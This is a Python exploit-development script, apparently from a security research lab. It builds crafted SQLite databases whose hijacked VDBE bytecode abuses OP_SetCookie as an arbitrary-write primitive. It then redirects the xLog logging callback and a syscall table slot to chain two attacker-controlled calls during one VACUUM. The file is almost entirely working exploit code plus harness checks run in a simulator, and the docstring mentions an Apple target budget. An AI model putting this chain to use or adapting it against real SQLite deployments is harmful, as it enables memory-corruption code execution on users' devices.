#!/usr/bin/env python3
"""exp_chain2.py - lab demo of TWO chained calls in ONE VACUUM via xLog.

Montage: identical to agents/xlog-lab / agents/stage2lab (dynamic 901-byte
payload in the aOp of the hijacked 8-opcode Vdbe, resumed at pc=4; slots 4..7
= OP_Goto(8); pivot OP_SetCookie P1=2 P2=301 -> MemPage.aData low32 = T-36,
then OP_SetCookie P1=2 P2=<signed dword index> writes 4 bytes at T + 4*P2).

Two routes are tested with Halt p1=11 p2=2 (which produces TWO sqlite3_log
events in the lab, cf. agents/gen-apple-nums §5):

  Route A (gadget + rewrite of pLogArg):
    call 1: xLog -> gadget -> T_unixclose(A0) -> F=write-8(src, &pLogArg)
            => pLogArg := T2  (T2 = struct { [T2+0x18]=S(fn2), [T2+0x20]=arg2 })
    call 2 (2nd sqlite3_log): xLog -> gadget(pLogArg=T2) -> fn2(arg2)

  Route B (direct X3 route, no gadget: xLog = S(T_unixclose)):
    call 1: _sqlite3_log -> T_unixclose(pLogArg=A0, 11, zMsg)
            -> F=write-8(src, &pLogArg) => pLogArg := A0b
    call 2 (2nd sqlite3_log): T_unixclose(pLogArg=A0b, 11, zMsg)
            -> F=write-8(src2, &nb_write_target2) => second 8-byte write

The lab binary is non-PIE (high32 = 0) so each 32-bit-bounded value costs one
SetCookie dword.  The Apple budget (21 opcodes static / 22 slots with slot 21)
is discussed in RAPPORT.md.
"""
import argparse, os, re, subprocess, sys
import common, gen_ff
import mkprog
from mkprog import op, check_framing

MARK_A = 0x55667788          # 32-bit arg for route A's second call
MARK_B = 0x11223344          # 32-bit value of route B's second write
MARK_A64 = 0x1122334455667788
MARK_B64 = 0xCAFEBABE12345678


def bswap32(v):
    return int.from_bytes((v & 0xffffffff).to_bytes(4, 'big'), 'little')


def check_budget(nwrites):
    slots = 8 + 1 + nwrites + 1
    return slots, slots <= 22


def make_prog(pa, writes, p1=11, p2=2):
    T = pa['xlog']
    ops = [op('Goto', p2=8) for _ in range(8)]
    ops.append(op('SetCookie', p1=2, p2=301, p3=bswap32((T - 36) & 0xffffffff)))
    for (D, val) in writes:
        assert (D - T) % 4 == 0, (hex(D), hex(T))
        idx = (D - T) // 4
        assert -0x80000000 <= idx <= 0x7fffffff, (hex(D), idx)
        ops.append(op('SetCookie', p1=2, p2=idx, p3=bswap32(val)))
    ops.append(op('Halt', p1=p1, p2=p2))
    return mkprog.make_payload(ops), ops


# ---------------------------------------------------------------- route A
def writes_A(pa, marker=MARK_A, marker_hi=None):
    """gadget route: call1 = T->F(write-8) rewrites pLogArg:=T2; call2 = fn2(arg2)."""
    T = pa['xlog']
    w = [
        (pa['xtest'], pa['unixclose']),          # [T+0x18] = S(T)  fn1 (via gadget)
        (pa['blocal'], pa['a0']),                # [T+0x20] = A0    arg1
        (pa['plogarg'], T),                      # pLogArg = T
        (pa['a0'] + 0x18, 0xffffffff),           # skip close(fd) in T
        (pa['a0'] + 0x68, pa['src']),            # arg0 = &src
        (pa['a0'] + 0x58, pa['plogarg']),        # arg1 = &pLogArg  (write-8 dst)
        (pa['src'] + 8, pa['t2']),               # [src+8] = T2 (new pLogArg)
        (pa['t2'] + 0x18, pa['fn2']),            # [T2+0x18] = S(fn2)
        (pa['t2'] + 0x20, marker & 0xffffffff),  # [T2+0x20] = arg2 low
        (pa['munmapslot'], pa['write8']),        # aSyscall.munmap <- F (write-8)
        (T + 0x00, pa['gadget']),                # xLog (last)
    ]
    if marker_hi is not None:
        w.insert(8, (pa['t2'] + 0x24, marker_hi & 0xffffffff))
    return w


# ---------------------------------------------------------------- route B
def writes_B(pa, marker=MARK_B, marker_hi=None):
    """direct route (X3): xLog = S(T); call1 rewrites pLogArg:=A0b; call2 = T->F again."""
    T = pa['xlog']
    w = [
        (pa['plogarg'], pa['a0']),               # pLogArg = A0
        (pa['a0'] + 0x18, 0xffffffff),           # skip close(fd) in T
        (pa['a0'] + 0x68, pa['src']),            # arg0 = &src
        (pa['a0'] + 0x58, pa['plogarg']),        # arg1 = &pLogArg  (write-8 dst)
        (pa['src'] + 8, pa['a0b']),              # [src+8] = A0b (new pLogArg)
        (pa['a0b'] + 0x18, 0xffffffff),          # skip close(fd) in T (2nd call)
        (pa['a0b'] + 0x68, pa['src2']),          # arg0b = &src2
        (pa['a0b'] + 0x58, pa['target2']),       # arg1b = &nb_write_target2
        (pa['src2'] + 8, marker & 0xffffffff),   # [src2+8] low
        (pa['munmapslot'], pa['write8']),        # aSyscall.munmap <- F (write-8)
        (T + 0x00, pa['unixclose']),             # xLog = S(T) (last)
    ]
    if marker_hi is not None:
        w.insert(9, (pa['src2'] + 12, marker_hi & 0xffffffff))
    return w


def run(tag, writes, p1=11, p2=2, quiet=False, extra_env=None):
    pa = common.probe()
    pay, ops = make_prog(pa, writes, p1=p1, p2=p2)
    slots, okb = check_budget(len(writes))
    ok, est, out = check_framing(pay)
    src = os.path.join(common.WORK, 'src_%s.db' % tag)
    db = os.path.join(common.WORK, '%s.db' % tag)
    outdb = os.path.join(common.WORK, 'o%s.db' % tag)
    common.gen_pw.build(src, pay, 42, 1016, None)
    gen_ff.build(src, db, [])
    env = dict(os.environ, NB_XLOG_TRACE='1', NB_SETCOOKIE='1', NB_FTSTAB='1',
               NB_JOP_TRACE='1', NB_JOP_MAX='4')
    if extra_env:
        env.update({k: str(v) for k, v in extra_env.items()})
    p = subprocess.run([common.SIM, 'run', db, outdb], capture_output=True, text=True,
                       env=env, timeout=180)
    open(os.path.join(common.HERE, 'logs', '%s.err' % tag), 'w').write(p.stderr)
    open(os.path.join(common.HERE, 'logs', '%s.out' % tag), 'w').write(p.stdout)
    if not quiet:
        print('# %s: slots=%d/22 writes=%d framing=%s est=%d Halt p1=%d p2=%d exit=%d'
              % (tag, slots, len(writes), ok, est, p1, p2, p.returncode))
        keys = ('NBXLOG_LOG', 'NBXLOG_GADGET', 'NBX2_CALL', 'NBX2_WRITE8', 'NBX2_UNIXCLOSE',
                'NBCH2_TARGET2', 'NBCH2_SUMMARY', 'NBXLOG_SUMMARY', 'NBSEGV ')
        for l in (p.stdout + '\n' + p.stderr).splitlines():
            if any(k in l for k in keys):
                print(' ', l[:230])
    return p, pa, ok, slots, okb, len(writes)


# ---------------------------------------------------------------- checks
def parse(pa, tag):
    err = open(os.path.join(common.HERE, 'logs', '%s.err' % tag)).read()
    out = open(os.path.join(common.HERE, 'logs', '%s.out' % tag)).read()
    txt = out + '\n' + err
    d = {}
    d['logs'] = len(re.findall(r'^NBXLOG_LOG ', txt, re.M))
    d['gadgets'] = len(re.findall(r'^NBXLOG_GADGET ', txt, re.M))
    d['gadget_lines'] = re.findall(r'^NBXLOG_GADGET .*$', txt, re.M)
    d['render_lines'] = re.findall(r'^NBXLOG_RENDER .*$', txt, re.M)
    d['target2_lines'] = re.findall(r'^NBCH2_TARGET2 .*$', txt, re.M)
    d['summary'] = [l for l in txt.splitlines() if l.startswith('NBCH2_SUMMARY(segv)')]
    d['x2summary'] = [l for l in txt.splitlines() if l.startswith('NBX2_SUMMARY(segv)')]
    d['unixclose'] = len(re.findall(r'^NBX2_UNIXCLOSE T ', txt, re.M))
    d['write8_lines'] = re.findall(r'^NBX2_WRITE8 .*$', txt, re.M)
    d['segv'] = 'NBSEGV ' in txt
    return d


def verdict_A(pa, tag, marker=MARK_A, expect_calls=2):
    d = parse(pa, tag)
    summ = d['summary'][-1] if d['summary'] else ''
    ok = (len(d['gadget_lines']) == expect_calls
          and 'fn=%016x' % pa['unixclose'] in d['gadget_lines'][0]
          and 'arg=%016x' % pa['a0'] in d['gadget_lines'][0])
    if expect_calls == 2:
        ok = ok and ('p=%#x' % pa['t2'] in d['gadget_lines'][1]
                     and 'fn=%016x' % pa['fn2'] in d['gadget_lines'][1]
                     and 'arg=%016x' % marker in d['gadget_lines'][1])
        ok = ok and ('hits=1' in ''.join(d['target2_lines']))
        ok = ok and ('target2_arg=0x%016x' % marker in summ)
        ok = ok and ('gadget=2 unixclose=1 write8=1 target2=1' in summ)
    else:
        ok = ok and d['logs'] == 1 and 'gadget=1 unixclose=1 write8=1 target2=0' in summ
    return ok, d


def verdict_B(pa, tag, marker=MARK_B, expect_calls=2):
    d = parse(pa, tag)
    summ = d['summary'][-1] if d['summary'] else ''
    if expect_calls == 2:
        ok = ('gadget=0 unixclose=2 write8=2 target2=0' in summ
              and 'target2_cell=0x%016x' % marker in summ
              and 'target=0x%016x' % 0xCAFEBABE12345678 in summ
              and 'a0_zero=1 a0b_zero=1' in summ)
    else:
        ok = ('gadget=0 unixclose=1 write8=1 target2=0' in summ
              and 'target2_cell=0x%016x' % 0x0BADF00DCAFE1234 in summ)
    return ok, d


def cmd_A(tag='A', marker=MARK_A, p2=2, quiet=False, marker_hi=None):
    pa = common.probe()
    w = writes_A(pa, marker, marker_hi=marker_hi)
    p, pa, okfr, slots, okb, nw = run(tag, w, p1=11, p2=p2, quiet=quiet)
    m = marker & 0xffffffff
    if marker_hi is not None:
        m |= (marker_hi & 0xffffffff) << 32
    good, d = verdict_A(pa, tag, m, expect_calls=2 if p2 == 2 else 1)
    print('%-8s calls=%d logs=%d framing=%s slots=%d/%s %s' %
          (tag, len(d['gadget_lines']), d['logs'], okfr, slots, 'OK' if okb else 'OVER',
           'PASS' if good else 'FAIL'))
    if not quiet:
        for l in d['gadget_lines']:
            print('   ', l[:200])
        print('   ', d['summary'][-1] if d['summary'] else '(no NBCH2_SUMMARY)')
    return good, d


def cmd_B(tag='B', marker=MARK_B, p2=2, quiet=False, marker_hi=None):
    pa = common.probe()
    w = writes_B(pa, marker, marker_hi=marker_hi)
    p, pa, okfr, slots, okb, nw = run(tag, w, p1=11, p2=p2, quiet=quiet)
    if marker_hi is None:
        m = marker
    else:
        m = (marker & 0xffffffff) | ((marker_hi & 0xffffffff) << 32)
    good, d = verdict_B(pa, tag, m, expect_calls=2 if p2 == 2 else 1)
    print('%-8s calls=%d write8=%d framing=%s slots=%d/%s %s' %
          (tag, d['unixclose'], len(d['write8_lines']), okfr, slots,
           'OK' if okb else 'OVER', 'PASS' if good else 'FAIL'))
    if not quiet:
        for l in d['write8_lines']:
            print('   ', l[:200])
        print('   ', d['summary'][-1] if d['summary'] else '(no NBCH2_SUMMARY)')
    return good, d


# ---------------------------------------------------------------- matrix
def matrix():
    """Sweep Halt p1/p2 on the plain xLog gadget payload: count sqlite3_log calls."""
    pa = common.probe()
    T = pa['xlog']
    w = [(pa['xtest'], pa['fn2']), (pa['blocal'], MARK_A64 & 0xffffffff),
         (T + 0x24, MARK_A64 >> 32), (pa['plogarg'], T), (T + 0x00, pa['gadget'])]
    rows = []
    for p1 in (1, 5, 11, 19, 26):
        for p2 in (0, 1, 2, 3, 4, 5):
            tag = 'mx_%02d_%d' % (p1, p2)
            p, pa, okfr, slots, okb, nw = run(tag, w, p1=p1, p2=p2, quiet=True)
            d = parse(pa, tag)
            rows.append((p1, p2, d['logs'], len(d['gadget_lines']), p.returncode))
            print('Halt p1=%-2d p2=%d : sqlite3_log=%d gadget=%d exit=%d' %
                  (p1, p2, d['logs'], len(d['gadget_lines']), p.returncode))
    open(os.path.join(common.HERE, 'logs', 'matrix.txt'), 'w').write(
        '\n'.join('%d %d %d %d %d' % r for r in rows) + '\n')
    mx = max(r[2] for r in rows)
    print('MAX sqlite3_log calls in one VACUUM over the matrix: %d' % mx)
    return rows


def repeat(route, n, marker):
    pa = common.probe()
    good = 0
    for i in range(n):
        tag = '%s_r%02d' % (route, i)
        if route in ('A', 'A64'):
            hi = (marker >> 32) if route == 'A64' else None
            w = writes_A(pa, marker & 0xffffffff, marker_hi=hi)
            p, pa2, okfr, slots, okb, nw = run(tag, w, p1=11, p2=2, quiet=True)
            g, d = verdict_A(pa2, tag, marker, 2)
        else:
            hi = (marker >> 32) if route == 'B64' else None
            w = writes_B(pa, marker & 0xffffffff, marker_hi=hi)
            p, pa2, okfr, slots, okb, nw = run(tag, w, p1=11, p2=2, quiet=True)
            g, d = verdict_B(pa2, tag, marker, 2)
        good += 1 if g else 0
    print('REPEAT %s: %d/%d PASS' % (route, good, n))
    return good == n


if __name__ == '__main__':
    ap = argparse.ArgumentParser()
    ap.add_argument('what', nargs='?', default='all',
                    choices=['all', 'A', 'A64', 'Actrl', 'B', 'Bctrl', 'B64', 'matrix', 'repA', 'repB'])
    ap.add_argument('--marker', type=lambda x: int(x, 0), default=None)
    a = ap.parse_args()
    if a.what == 'A':
        sys.exit(0 if cmd_A('A', a.marker or MARK_A)[0] else 1)
    if a.what == 'A64':
        sys.exit(0 if cmd_A('A64', MARK_A64 & 0xffffffff, marker_hi=MARK_A64 >> 32)[0] else 1)
    if a.what == 'Actrl':
        sys.exit(0 if cmd_A('Actrl', a.marker or MARK_A, p2=0)[0] else 1)
    if a.what == 'B':
        sys.exit(0 if cmd_B('B', a.marker or MARK_B)[0] else 1)
    if a.what == 'Bctrl':
        sys.exit(0 if cmd_B('Bctrl', a.marker or MARK_B, p2=0)[0] else 1)
    if a.what == 'B64':
        sys.exit(0 if cmd_B('B64', MARK_B64 & 0xffffffff, marker_hi=MARK_B64 >> 32)[0] else 1)
    if a.what == 'matrix':
        matrix()
        sys.exit(0)
    if a.what == 'repA':
        sys.exit(0 if repeat('A', 12, MARK_A) else 1)
    if a.what == 'repB':
        sys.exit(0 if repeat('B', 12, MARK_B) else 1)
    # all
    ok = True
    ok &= cmd_A('A', MARK_A)[0]
    ok &= cmd_A('A64', MARK_A64 & 0xffffffff, marker_hi=MARK_A64 >> 32)[0]
    ok &= cmd_A('Actrl', MARK_A, p2=0)[0]
    ok &= cmd_B('B', MARK_B)[0]
    ok &= cmd_B('Bctrl', MARK_B, p2=0)[0]
    ok &= cmd_B('B64', MARK_B64 & 0xffffffff, marker_hi=MARK_B64 >> 32)[0]
    matrix()
    ok &= repeat('A', 12, MARK_A)
    ok &= repeat('A64', 12, MARK_A64)
    ok &= repeat('B', 12, MARK_B)
    ok &= repeat('B64', 12, MARK_B64)
    print('ALL %s' % ('PASS' if ok else 'FAIL'))
    sys.exit(0 if ok else 1)
